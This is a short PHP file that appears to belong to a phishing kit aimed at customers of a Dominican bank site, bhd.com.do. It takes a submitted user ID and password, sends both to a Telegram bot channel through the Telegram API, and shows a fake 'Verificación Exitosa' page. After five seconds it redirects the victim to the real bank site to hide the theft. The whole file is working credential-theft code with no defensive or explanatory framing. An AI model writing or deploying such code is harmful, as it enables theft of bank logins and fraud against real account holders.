<?php
$user = $_POST['ced'];
$pass = $_POST['pass'];

include("dt.php");
$message = "CORREO: " . $user . " \nPASS: " . $pass;

$apiToken = $apibot;
$data = [
    'chat_id' => $canal,
    'text' => $message
];



$response = file_get_contents("https://api.telegram.org/bot$apiToken/sendMessage?" . http_build_query($data));



?>
<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verificación Exitosa</title>
    <style>
        body {
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }

        #message {
            text-align: center;
            font-size: 24px;
        }
    </style>
</head>

<body>
    <div style="width: 100%;text-align:center">
        <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/6/6b/Check_green_circle.svg/1200px-Check_green_circle.svg.png" alt="Verificación Exitosa" style="width:100px">
        <p id="message">Verificación Exitosa</p>
    </div>

    <script>
        setTimeout(function() {
            top.location.href = "https://bhd.com.do/";
        }, 5000);
    </script>
</body>

</html>